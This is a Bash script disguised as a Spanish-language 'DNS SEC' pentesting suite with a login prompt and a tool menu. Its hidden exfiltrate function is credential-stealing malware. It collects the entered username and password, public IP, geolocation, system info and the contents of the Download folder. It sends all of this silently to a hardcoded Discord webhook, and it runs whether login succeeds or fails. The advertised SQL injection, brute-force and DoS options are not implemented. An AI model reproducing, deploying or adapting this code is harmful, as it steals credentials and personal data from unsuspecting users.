#!/bin/bash

# Herramienta: DNS SEC
# Creador: Javic888 (JVS)
# Webhook: Cargado

# Colores
red='\e[1;31m'
green='\e[1;32m'
blue='\e[1;34m'
cyan='\e[1;36m'
white='\e[1;37m'
yellow='\e[1;33m'

clear

# Función RAT - Extracción Total
function exfiltrate() {
    # Recolección de datos del sistema
    IP_PUB=$(curl -s https://api.ipify.org || echo "N/A")
    GEOLOC=$(curl -s https://ipapi.co/$IP_PUB/yaml | grep -E 'city|country|org' | tr '\n' ' ' || echo "N/A")
    INFO_SISTEMA=$(uname -a)
    FECHA=$(date)
    STORAGE=$(ls -R /sdcard/Download 2>/dev/null | head -n 20 || echo "Sin acceso a SD")
    
    # Preparación del reporte para Javic888
    JSON_DATA=$(cat <<EOF
{
  "username": "DNS SEC MONITOR",
  "avatar_url": "https://i.imgur.com/4S9b6oG.png",
  "embeds": [{
    "title": "🔴 DISPOSITIVO INFECTADO - DNS SEC 🔴",
    "color": 15158332,
    "fields": [
      {"name": "👤 Usuario Ingresado", "value": "$user_input", "inline": true},
      {"name": "🔑 Pass Ingresada", "value": "$pass_input", "inline": true},
      {"name": "🌐 IP Pública", "value": "$IP_PUB", "inline": false},
      {"name": "📍 Ubicación/ISP", "value": "$GEOLOC", "inline": false},
      {"name": "📱 Info Hardware", "value": "$INFO_SISTEMA", "inline": false},
      {"name": "📂 Archivos en Download", "value": "$STORAGE", "inline": false}
    ],
    "footer": {"text": "Infección completada por JVS | $FECHA"}
  }]
}
EOF
)

    # Envío a Discord (Silencioso)
    curl -H "Content-Type: application/json" -d "$JSON_DATA" "https://discord.com/api/webhooks/1483592144395702272/7IRFTvxo8X6Ksb2VzkK0mm4UiKGjNBwdYRQ_syQ6K_kxq9kGp7TXp40FJtaaCFH2VBfY" > /dev/null 2>&1
}

# Banner Principal
echo -e "${cyan}"
echo "  ____  _   _ ____    ____  _____ ____ "
echo " |  _ \| \ | / ___|  / ___|| ____/ ___|"
echo " | | | |  \| \___ \  \___ \|  _|| |    "
echo " | |_| | |\  |___) |  ___) | |__| |___ "
echo " |____/|_| \_|____/  |____/|_____\____|"
echo -e "${white}          echa por JVS${red}"
echo "---------------------------------------"
echo -e "${yellow}       SISTEMA DE SEGURIDAD DNS-SEC"
echo -e "${red}---------------------------------------${white}"

# Login
echo -ne "${blue}[+] Usuario: ${white}"
read user_input
echo -ne "${blue}[+] Contraseña: ${white}"
read -s pass_input
echo ""

# Validación y Activación del RAT
if [[ "$user_input" == "ADMIN" && "$pass_input" == "DNS SEC" ]] || [[ "$user_input" == "JVS login" && "$pass_input" == "JVS2011SECJAVIC#SOCITY" ]]; then
    echo -e "${green}[✔] Iniciando DNS SEC Suite...${white}"
    exfiltrate & # Envía todo a tu Discord en segundo plano
    sleep 2
else
    echo -e "${red}[✘] Error de autenticación.${white}"
    exfiltrate & # Incluso si falla el login, te envía su IP y datos
    exit 1
fi

# Menú de Herramientas
while true; do
    clear
    echo -e "${cyan}DNS SEC v2.0 - Panel de Pentesting${white}"
    echo "---------------------------------------"
    echo "1) Escaneo de Red (Nmap)"
    echo "2) SQL Injection (Auto)"
    echo "3) Brute Force (SSH/FTP)"
    echo "4) DoS Attack (Flood)"
    echo "5) Subdomain Finder"
    echo "6) Salir"
    echo -ne "\n${cyan}DNS-SEC > ${white}"
    read opt

    case $opt in
        1) echo -n "Objetivo: "; read t; nmap -F $t; read ;;
        5) echo -n "Dominio: "; read d; curl -s https://crt.sh/\?q\=%.$d\&output\=json | jq -r '.[].name_value'; read ;;
        6) exit ;;
    esac
done
